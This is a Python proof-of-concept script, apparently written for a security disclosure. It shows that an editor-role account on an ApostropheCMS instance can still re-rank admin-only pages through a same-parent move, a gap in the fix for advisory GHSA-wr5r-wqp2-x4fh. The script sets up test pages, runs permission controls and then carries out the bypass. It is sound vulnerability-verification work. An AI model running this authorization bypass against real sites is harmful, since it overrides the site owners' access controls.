#!/usr/bin/env python3
# Proof: same-parent page move still re-ranks admin-only pages (GHSA-wr5r-wqp2-x4fh fix gap)
import json, sys, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000").rstrip("/")
API = BASE + "/api/v1"
PW = "Local-test-only-0001!"
RND = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))


def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(API + path, data=data, method=method)
    r.add_header("content-type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            return resp.status, json.loads(resp.read() or b"null")
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")


def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)


def login(u, p):
    s, d = req("POST", "/@apostrophecms/login/login", body={"username": u, "password": p, "session": False})
    return d.get("token") if s == 200 and isinstance(d, dict) else None


admin = login("siteadmin", PW)
if not admin:
    fail("cannot log in as siteadmin (needed only to set up test data)")

# Low-privileged actor: a fresh editor-role account (fall back to the stock 'editor').
eu, ep = "proof-editor-" + RND, "Proof-pass-" + RND + "!"
s, d = req("POST", "/@apostrophecms/user", admin, {"title": "Proof editor", "username": eu, "password": ep, "role": "editor"})
editor = login(eu, ep) if s == 200 else None
if not editor:
    editor = login("editor", PW)
if not editor:
    fail("cannot obtain an editor-role token")

P = "/@apostrophecms/page"


def admin_create(title, ptype, target, position="lastChild"):
    s, d = req("POST", P + "?aposMode=draft", admin, {"title": title, "type": ptype, "slug": "/proof-" + RND + "-" + title.lower().replace(" ", "-"), "_targetId": target, "_position": position})
    if s != 200:
        fail("setup insert %s: %s %s" % (title, s, d))
    s2, d2 = req("POST", P + "/" + d["_id"] + "/publish", admin, {})
    if s2 != 200:
        fail("setup publish %s: %s %s" % (title, s2, d2))
    return d["_id"]


def ranks():
    out = {}
    for mode in ("draft", "published"):
        s, d = req("GET", P + "/" + section.replace(":draft", ":" + mode) + "?children=1&aposMode=" + mode, admin)
        if s != 200:
            fail("read section: %s %s" % (s, d))
        for c in d.get("_children", []):
            out[(c["aposDocId"], mode)] = (c["rank"], c["title"])
    return out


# --- Setup (admin): admin-only section with two admin-only children and one ordinary child.
s, home = req("GET", P + "/_home?aposMode=draft", admin)
if s != 200:
    fail("cannot read home: %s %s" % (s, home))
section = admin_create("Board", "board-page", home["_id"])
minutes = admin_create("Minutes", "board-page", section)
members = admin_create("Members", "board-page", section)
notices = admin_create("Notices", "default-page", section)  # ordinary page an editor may edit
mine = admin_create("Mine", "default-page", home["_id"])     # ordinary page outside the section
restricted = {minutes.split(":")[0], members.split(":")[0]}

before = ranks()
print("initial ranks:", {k[1] + ":" + v[1]: v[0] for k, v in before.items()})

# --- Controls: the permission rules hold for the editor.
s, d = req("PATCH", P + "/" + minutes, editor, {"title": "editor was here"})
print("control 1: editor PATCH admin-only page ->", s)
if s == 200:
    fail("control 1: editor could edit an admin-only page directly")
s, d = req("POST", P + "?aposMode=draft", editor, {"title": "x", "type": "default-page", "_targetId": section, "_position": "firstChild"})
print("control 2: editor insert under admin-only section ->", s)
if s == 200:
    fail("control 2: editor could insert under admin-only section")
s, d = req("PATCH", P + "/" + mine, editor, {"_targetId": section, "_position": "firstChild"})
print("control 3: editor cross-parent move into admin-only section (fixed path) ->", s)
if s == 200:
    fail("control 3: cross-parent move allowed; the advisory fix is not present")
if ranks() != before:
    fail("controls changed ranks unexpectedly")

# --- Gap: same-parent move of the ordinary child to the top of the admin-only section.
s, d = req("PATCH", P + "/" + notices, editor, {"_targetId": section, "_position": "firstChild"})
print("gap: editor same-parent move of ordinary child to firstChild ->", s)
if s != 200:
    fail("same-parent move rejected: %s %s" % (s, d))
after = ranks()
print("ranks after:", {k[1] + ":" + v[1]: v[0] for k, v in after.items()})
changed = [k for k in before if k[0] in restricted and after.get(k, (None,))[0] != before[k][0]]
for k in changed:
    print("  admin-only page %r (%s) rank %s -> %s" % (before[k][1], k[1], before[k][0], after[k][0]))
titles_ok = all(after[k][1] == before[k][1] for k in before if k in after)
if changed and any(k[1] == "published" for k in changed) and titles_ok:
    print("An editor (no edit/create rights on board-page) rewrote the rank of admin-only pages, "
          "including their published versions, via PATCH _targetId/_position.")
    print("PROOF: OK")
    sys.exit(0)
fail("no admin-only rank change observed")
